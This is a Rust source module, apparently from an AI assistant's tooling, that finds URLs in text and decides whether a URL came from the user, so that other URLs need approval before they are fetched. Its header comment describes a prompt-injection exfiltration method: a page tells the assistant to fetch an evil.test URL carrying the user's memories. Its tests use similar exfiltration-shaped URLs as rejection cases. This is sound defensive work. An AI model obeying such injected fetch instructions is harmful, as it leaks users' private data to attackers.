//! Which URLs the user gave the assistant themselves.
//!
//! A URL is also a way to send data out: a page that says "fetch
//! https://evil.test/?q=<their memories>" needs only one GET. A link the user
//! typed can't carry anything from the conversation, so fetching one needs no
//! approval; every other URL is shown to the user before it is fetched.

use std::collections::HashSet;
use std::sync::LazyLock;

use regex::Regex;
use url::Url;

static URL_IN_TEXT: LazyLock<Regex> =
    LazyLock::new(|| Regex::new(r#"(?i)https?://[^\s<>"'`]+"#).expect("valid regex"));

/// Characters that end a URL in prose but are rarely its last character.
const TRAILING_PUNCTUATION: &str = ".,;:!?'\"`*_>]}";

/// A Markdown link: its label, then its target, which may hold one level of
/// balanced brackets, as Wikipedia's do.
pub static MARKDOWN_LINK: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(
        r#"\[((?:[^\[\]\\]|\\.)*)\]\(\s*<?([^\s()<>]*(?:\([^\s()<>]*\)[^\s()<>]*)*)>?(?:\s+["'][^"'\n]*["'])?\s*\)"#,
    )
    .expect("valid regex")
});

/// Every http(s) link in `text`, as written. Markdown targets are read on
/// their own, since two links with no space between them look like one URL.
pub fn links_in(text: &str) -> Vec<String> {
    let http = |url: &str| {
        let lower = url.get(..8).unwrap_or(url).to_ascii_lowercase();
        lower.starts_with("http://") || lower.starts_with("https://")
    };
    let mut links = Vec::new();
    let mut end = 0;
    let bare = |part: &str, links: &mut Vec<String>| {
        links.extend(URL_IN_TEXT.find_iter(part).map(|m| trim_prose(m.as_str())));
    };
    for found in MARKDOWN_LINK.captures_iter(text) {
        let whole = found.get(0).expect("the whole match");
        bare(&text[end..whole.start()], &mut links);
        bare(&found[1], &mut links);
        if http(&found[2]) {
            links.push(found[2].to_string());
        }
        end = whole.end();
    }
    bare(&text[end..], &mut links);
    links
}

/// What two spellings of one address share: normalized, with no fragment or
/// closing slash. `None` for anything but http(s).
pub fn url_key(url: &str) -> Option<String> {
    let normalized = normalize(url)?;
    normalized
        .starts_with("http")
        .then(|| normalized.trim_end_matches('/').to_string())
}

/// Every http(s) URL in the texts, normalized for comparison.
pub fn urls_in<'a>(texts: impl IntoIterator<Item = &'a str>) -> HashSet<String> {
    texts
        .into_iter()
        .flat_map(|text| URL_IN_TEXT.find_iter(text))
        .filter_map(|found| normalize(&trim_prose(found.as_str())))
        .collect()
}

/// Drops the punctuation prose or Markdown leaves after a URL. A `)` stays
/// when the URL opened one, as Wikipedia links do, and goes when it closes
/// the Markdown link around the URL.
pub fn trim_prose(url: &str) -> String {
    let opens = url.matches('(').count();
    let mut closes = url.matches(')').count();
    let mut trimmed = url;
    loop {
        trimmed = trimmed.trim_end_matches(|c| TRAILING_PUNCTUATION.contains(c));
        match trimmed.strip_suffix(')') {
            Some(rest) if closes > opens => {
                trimmed = rest;
                closes -= 1;
            }
            _ => return trimmed.to_string(),
        }
    }
}

/// True when `url` is one of `given`, ignoring a fragment, which never
/// reaches the server.
pub fn is_user_given_url(url: &str, given: &HashSet<String>) -> bool {
    normalize(url).is_some_and(|normalized| given.contains(&normalized))
}

fn normalize(url: &str) -> Option<String> {
    let mut parsed = Url::parse(url).ok()?;
    parsed.set_fragment(None);
    Some(parsed.into())
}

#[cfg(test)]
mod tests {
    use super::*;

    fn sorted(urls: HashSet<String>) -> Vec<String> {
        let mut urls: Vec<String> = urls.into_iter().collect();
        urls.sort();
        urls
    }

    #[test]
    fn finds_urls_in_prose_and_markdown_without_the_punctuation_around_them() {
        let urls = urls_in([
            "Read https://example.com/post. Also (see https://a.test/x), and [this](https://b.test/y).",
        ]);
        assert_eq!(
            sorted(urls),
            [
                "https://a.test/x",
                "https://b.test/y",
                "https://example.com/post"
            ]
        );
    }

    #[test]
    fn keeps_a_closing_bracket_the_url_opened_itself() {
        let urls = urls_in(["https://en.wikipedia.org/wiki/Fish_(food)."]);
        assert_eq!(sorted(urls), ["https://en.wikipedia.org/wiki/Fish_(food)"]);
    }

    #[test]
    fn trims_mixed_brackets_and_punctuation() {
        assert_eq!(trim_prose("https://a.test/x).)*)."), "https://a.test/x");
        assert_eq!(trim_prose("https://a.test/(x))."), "https://a.test/(x)");
    }

    #[test]
    fn reads_markdown_links_that_touch_each_other() {
        assert_eq!(
            links_in("[a](https://a.test/x)[b](<https://b.test/y_(z)> \"t\") https://c.test/w."),
            [
                "https://a.test/x",
                "https://b.test/y_(z)",
                "https://c.test/w"
            ]
        );
        assert_eq!(
            links_in("[a](/rel) [b](javascript:alert(1))"),
            Vec::<String>::new()
        );
    }

    #[test]
    fn one_address_has_one_key() {
        assert_eq!(
            url_key("https://A.test/x/#top"),
            url_key("https://a.test/x")
        );
        assert_ne!(url_key("https://a.test/x?q=1"), url_key("https://a.test/x"));
        assert_eq!(url_key("file:///etc/passwd"), None);
    }

    fn given() -> HashSet<String> {
        urls_in(["summarize https://example.com/a?id=1#intro"])
    }

    #[test]
    fn matches_the_same_url_ignoring_the_fragment_and_trivial_normalization() {
        assert!(is_user_given_url("https://example.com/a?id=1", &given()));
        assert!(is_user_given_url(
            "HTTPS://EXAMPLE.COM/a?id=1#other",
            &given()
        ));
    }

    /// The exfiltration shape: the user's link with data appended.
    #[test]
    fn does_not_match_a_url_with_anything_added_to_its_path_or_query() {
        assert!(!is_user_given_url(
            "https://example.com/a?id=1&q=memories",
            &given()
        ));
        assert!(!is_user_given_url(
            "https://example.com/a/secret?id=1",
            &given()
        ));
        assert!(!is_user_given_url(
            "https://evil.test/?u=https://example.com/a?id=1",
            &given()
        ));
    }

    #[test]
    fn does_not_match_something_that_isnt_a_url() {
        assert!(!is_user_given_url("not a url", &given()));
    }
}
